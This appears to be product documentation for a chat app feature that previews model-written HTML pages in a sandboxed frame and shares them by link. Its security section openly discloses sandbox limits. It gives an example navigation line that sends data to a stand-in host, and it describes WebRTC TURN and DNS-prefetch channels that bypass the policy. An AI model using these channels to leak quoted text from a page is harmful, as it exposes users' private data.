# Pages and pictures from a model

Ask an assistant for a web page, a small tool or a picture, and Kera can show it beside the chat. The preview is what is in the answer and nothing more; to hand a page to a colleague you can make a [link](#links-to-a-page), which keeps a copy of one version.

## What a person sees

- A **finished** `html` or `svg` block in an answer has a **Preview** button. Nothing opens by itself, and a block that is still streaming has no button.
- The panel on the right has **Preview** and **Code** tabs, **Download**, and, when the chat holds more than one page, a list of **versions** (newest first). Asking the model to change the page makes a new block, so that is a new version; the list reads the answers already on screen.
- On a small screen the panel sits below the chat. It closes when you open another chat.
- A shared chat (`/s/...`) has the same buttons, but no **Get link**: only the chat's owner can make a link.
- An `.html` file the code interpreter or a Cowork task made opens as a page too: in the panel when you are in a chat, in the file window when you are on a task's page.
- A `markdown` block has a **Download .md** button. Markdown already shows as text in the chat.

## Links to a page

A link lets other people open one page you made, without sharing the whole chat. By default they have to be signed in to your Kera. An admin can also allow **public** links (below), which open without signing in.

- **Who can make one:** the owner of a saved chat who may share chats (the permission `chat.share`, the same one as sharing a chat). There is no **Get link** in a temporary chat, in a shared chat (`/s/...`), for a picture (`svg`) or for an `.html` file chip.
- **Make it:** open the page's Preview and press **Get link**. The panel then shows the address (`/a/<id>`) with **Copy**, **Update link** and **Remove link**. The link belongs to the page, not to one version: the panel shows it on every version of that page in the chat (the versions list), and after you reload the chat it is still there.
- **What it keeps:** a copy of the version on screen, up to 1 MiB. It does not follow the chat by itself: ask for changes, pick the new version in the panel and press **Update link**; the address stays the same and now shows that version. (Kera cannot tell a changed page from a different one: every `html` block of the chat is a version, so a chat has one link at a time (per branch, if you edited an earlier question). To link a different page, remove the link first or ask for it in a new chat.) Deleting the chat deletes its links.
- **Who can open it:** anyone signed in to your Kera. Someone who is not signed in is asked to sign in and comes back to the page. If your Kera lets anyone create an account, that means anyone who does. A [public link](#public-links) is the exception.
- **Remove it:** **Remove link** in the panel, or on the page itself when you open your own link. From then on the address says "This page is not available" to everyone, including you, and the page stays in the chat. An admin can also revoke any link, from Admin > Page links. Making a link again gives a new address.
- **The address:** 26 random lowercase letters and digits (128 bits from the operating system's random source), not a counter or a time. It cannot be guessed, but anyone who has it can pass it on.
- **What people see:** a thin Kera header over the page, with its title, "Made with AI by {owner}", "Do not enter passwords here" and, when an admin has set one, a [Report link](#the-report-link). The page runs in the same frame as the preview (below): it has no network and cannot reach Kera. The address is only the app shell; the page's text comes as JSON and is handed to the frame as `srcdoc`. **No Kera address ever returns the page as a document**, so a link cannot become a script running on your Kera's own address.
- **What the log records:** `artifact.publish`, `artifact.update` and `artifact.unpublish` (the link and the chat, never the page). An update that changes who can open the link also carries `visibility` (`public` or `signed_in`), and the log reads "made a published page public". See [audit.md](audit.md).
- **The routes:** `POST /api/v1/artifacts` (`chat_id`, `message_id`, `title`, `content`), `POST /api/v1/artifacts/{id}` (the owner replaces `title`, `content` and/or `visibility`), `DELETE /api/v1/artifacts/{id}` (the owner or an admin), `GET /api/v1/artifacts/{id}` (the page; a signed-in user, or anyone for a public link, see below), `GET /api/v1/artifacts?chat_id=<id>` (the chat owner's links of that chat: `id`, `title`, `message_id`, `visibility`, `updated_at`), `GET /api/v1/admin/artifacts` (admins: every link, below). All need a signed-in user except reading a public link. Making and updating need `chat.share`; reading and removing do not.

## Public links

A public link opens for **anyone who has the address, without signing in**, including people outside your company. It is off until an admin allows it and the owner chooses it for one link.

- **Allow it (admin):** Settings > Chat > **Links to pages** > **Allow public links** (the setting `artifacts.public`, default off). `kera apply` has no key for it.
- **Make one public (owner):** with the setting on, a link in the panel has a switch, **Anyone with the link**. Switching it on first shows a warning: anyone with the address can open the page without signing in, it may be passed on, nothing private belongs on it, and a page can still look like a sign-in form. Switching it off needs no question. Making a link public needs `chat.share` and a link of your own, like changing the page. With the setting off the switch is not shown, and the server answers 403 "Public links are switched off".
- **What a signed-out visitor gets:** only the page (`GET /api/v1/artifacts/{id}` answers 200 with the title, the owner's name, the page text and the times). It has no `mine` and no `visibility`, and no other route opens without sign-in. Every other signed-out request, an unknown address and a link that is not public included, gets the same 401, so a visitor learns nothing about which addresses exist. The owner's name is shown to everyone who has the link: their display name, or the part of their address before the `@` when they have none.
- **Switching the setting off** hides every public link at once: signed-out visitors get 401 and the page asks them to sign in; people who are signed in still open them as before. Nothing is deleted or changed, and switching it on again opens them again. An owner can always switch their own link back to signed-in only.
- **Not indexed, not cached:** the answer carries `X-Robots-Tag: noindex, nofollow`, `Cache-Control: private, no-store`, `Content-Type: application/json` and `X-Content-Type-Options: nosniff`; the shell of `/a/...` carries `X-Robots-Tag: noindex, nofollow` too. Kera has no sitemap.
- **No rate limit:** Kera limits sign-in attempts, but nothing limits how often an unauthenticated address is asked for. The address cannot be guessed (above); if you need a limit on a public link, put it in the reverse proxy (Cloudflare, nginx).
- **The warning stays.** A public page is on your own address, so the header ("Made with AI by {owner}", "Do not enter passwords here") and the frame's limits (no network, no navigation, no popups) are what protect a visitor. A page can still show a believable sign-in form. Allow public links only where you accept that.

### Admin > Page links

Lists every link, newest change first (up to 500): the page title (opens it in a new tab), the owner, **who can open it** (Signed in, Public, or "Public (off)" for a link marked public while the setting is off) and when it changed. **Revoke** asks first, then takes the link down for everyone with the same call the owner uses (`DELETE /api/v1/artifacts/{id}`); the log records `artifact.unpublish` with you as the actor. The list holds no page text. A note above it says whether public links are on.

### The Report link

An admin can add a **Report** link to the header of every page opened from a link (`/a/<id>`): Settings > Chat > **Links to pages** > **Report link** (the setting `artifacts.report_url`, default empty, so no link). Whoever opens a page sees it, signed in or not; it is the same address for every page.

- **What it takes:** `mailto:` (for example `mailto:abuse@example.com`) or `https:` (with a host, and no user name or password in it). Anything else (`javascript:`, `data:`, `http:`, a relative address, a mailto with no address) is refused with an error when it is saved. Spaces around it are removed. `kera apply` has no key for it.
- **What the link does:** an `https:` address opens in a new tab with `rel="noopener noreferrer"`; a `mailto:` address opens the mail program. Kera adds nothing to the address, so it says nothing about which page is reported: if you want that, point the link at a form and ask people to paste the address of the page.
- **What is sent to the browser:** only that one string, in the public UI config (`features.reportUrl`, beside `features.publicLinks`). A stored value that is not a valid `mailto:` or `https:` address (written into the database by hand) is sent as empty, and the page makes a link only of those two kinds again.
- **It is not a moderation tool.** Nothing is sent to Kera and nothing is recorded; the address you choose receives the report. Revoke (Admin > Page links) is how an admin takes a page down.

What links do not do yet:

- A page is one file, with no network and no `localStorage` (the table above). Allowing those safely needs a separate web address that serves only pages; that is not built.
- A link to a picture (`svg`) and to a file is not offered.
- The page on the link is what the owner chose, not a screen check: the header warning and the frame's limits are what protect people. A page can still show a believable sign-in form. Do not type a password into a page, on a link or not.

## Ask for a page the way that works

The model writes the page as text, so any model can do it. Pages run **without network access** (below), so ask for one self-contained file. An admin can add this to an assistant's instructions (Workspace > Models):

> For a page or small app, reply with one complete HTML file in a single html block. Inline all CSS and JS. Load nothing from the network. Keep state in memory (no localStorage).

To change a page, ask for the change; the model should write the whole file again.

## What works and what does not

A page runs with scripts, but it cannot load anything from anywhere.

| Works | Shows nothing, or breaks |
|---|---|
| Plain HTML, CSS and JavaScript in the file | Tailwind, Chart.js, React or any other library from a CDN |
| Inline SVG charts, canvas, games, calculators, timers | Google Fonts and other web fonts (a `data:` font works) |
| Pictures and fonts written into the file as `data:` addresses | `fetch`, forms that submit, WebSockets, pictures from a web address |
| Keeping state in memory while the page is open | `localStorage` and cookies (they throw: the page has no origin of its own) |
| `alert`, `confirm`, `prompt` | `eval` and `new Function` |
| | Links in the page, `<meta refresh>` and `location = ...`: the frame may not go to another address, so it shows as blocked and the panel names the address |
| | Links that open a new window (`window.open`, `target="_blank"`) |

When the page tries to load something, a line under the tabs says so: "This page tried to load cdn.example; pages cannot use the network." That line is the first thing to look at when a page comes out blank. A page that needs React with JSX is not supported; ask for plain JavaScript.

An `svg` block is drawn as a picture, so it runs no script at all.

## What keeps a page contained

A model can quote a knowledge file, a web page or a ticket in what it writes, and a page written to send that text out must have no way to. So:

- The page runs in an `iframe` with `sandbox="allow-scripts allow-modals"`. It does not get the page's origin, so it cannot read Kera's screen, cookies or data, and there is no popup, form post or navigation of the window around it.
- The page's document starts with a Content-Security-Policy that allows no network: `default-src 'none'`, `connect-src 'none'`, images, media and fonts only from `data:` and `blob:`, no forms, no `<base>`. A script in the page cannot remove it, and if the page sets a policy of its own, both apply.
- A page's policy cannot stop the page sending its own frame to an address (`location = "https://elsewhere/?d=..."`, a link, `<meta refresh>`), and that would carry text out in the address. The app's own policy does: `web/index.html` has `frame-src 'self'`, so a frame in Kera may only load Kera's own addresses (the diagram frame, a PDF). A page frame is handed its text and has no address, so it is not affected. If you serve the web app yourself, keep that line.
- The page is never a Kera address: it is handed to the frame as text (`srcdoc`), so nothing for a reverse proxy to serve and nothing a browser can open as a document. A link (`/a/<id>`) is the app's own page, which fetches the text as JSON and hands it to the same kind of frame.

What this does not cover, so you can decide:

- **A page can still send out what it holds through WebRTC and through DNS lookups of names it writes.** Both go around the page's content policy and its sandbox. Measured on 2026-12-18 in Chrome 151 (Linux), in the real preview panel, against a listener on the same machine; Firefox and Safari were not tried. The page holds only what the model wrote into it, a person has to press Preview, and each lookup or message carries little, but it is not zero. Do not preview a page from an answer you would not trust with the text it quotes. Nothing in Kera closes either one; what was tried:
  - **WebRTC (open).** A page that creates an `RTCPeerConnection` with a TURN server and puts text in its user name made the browser send that text, in the clear, to the address of the TURN server (the listener received the text in a UDP packet). The policy `webrtc 'block'` has no effect in this Chrome (as an HTTP header on a page, which was also tried with experimental web features on, or as a `<meta>` in the frame). Deleting `RTCPeerConnection` from the frame by script stopped a page that calls it directly, and did not stop a page that puts the same call in an `<iframe srcdoc>`: that child frame has its own untouched copy of the browser's objects, inherits the sandbox and the policy but not the script, and sent the text. `frame-src 'none'` and `child-src 'none'` do not apply to `srcdoc` frames, so they do not stop it either. So nothing was shipped for WebRTC: a mitigation a page can switch off with one line of markup would only say that it was closed.
  - **DNS lookups (open).** `<link rel="dns-prefetch">` and `<link rel="preconnect">` made the browser look up the name in them, whether they were in the page's markup, made by script, or in a child `srcdoc` frame, and so did the host name of a WebRTC server. The names are the only thing sent (at most 253 characters, 63 per part) but a page can ask for many. Measured is the browser asking its resolver (the browser's own network log), not a name server receiving it. What the page's policy does stop, with no lookup seen: `<img>`, `<link rel="prefetch">` and `<link rel="preload">`; a link in the page that nobody clicks caused none either. Reduced? No: `<meta http-equiv="x-dns-prefetch-control" content="off">` changed nothing (the lookups still happened, and a page can set it back to "on"), and removing the hint links by script as they appear changed nothing either. Nothing was shipped for DNS.
  - **What is closed:** every request that names an address (`fetch`, forms, pictures, scripts, fonts, WebSockets, frames, navigation, `<meta refresh>`) is stopped by the policy and the app's `frame-src 'self'` above; those were measured with a listener that logs every request, and none reached it.
- A page can show a believable sign-in form. Whatever is typed into it could leave only by the narrow ways above, but do not type a password into a page.
- **A downloaded page is an ordinary file.** Opened from your computer it has no policy and no sandbox and can load whatever its code names. The same holds for the file a code interpreter run saved, when you download it.
- A page that loops forever can freeze the whole browser tab, Kera included, because the page and Kera share it. Reload the tab.

## Troubleshooting

| What you see | Why, and what to do |
|---|---|
| No Preview button | The block is not marked `html` or `svg`, or the answer is still streaming. Ask the model to put the page in a single html block. |
| Blank page, a line about a host | The page loads a library or font from that host. Ask for a version with everything inline. |
| The page loads but does nothing | Open the Code tab and look for `localStorage`, `fetch` or `eval`; the page throws on them. Ask for in-memory state. |
| Button text or layout looks unstyled | The styles came from a CDN (Tailwind is the usual one). Ask for plain CSS in a `<style>` block. |
| An `svg` does not draw | It is not valid SVG (the Code tab shows what the model wrote). Ask for it again. |
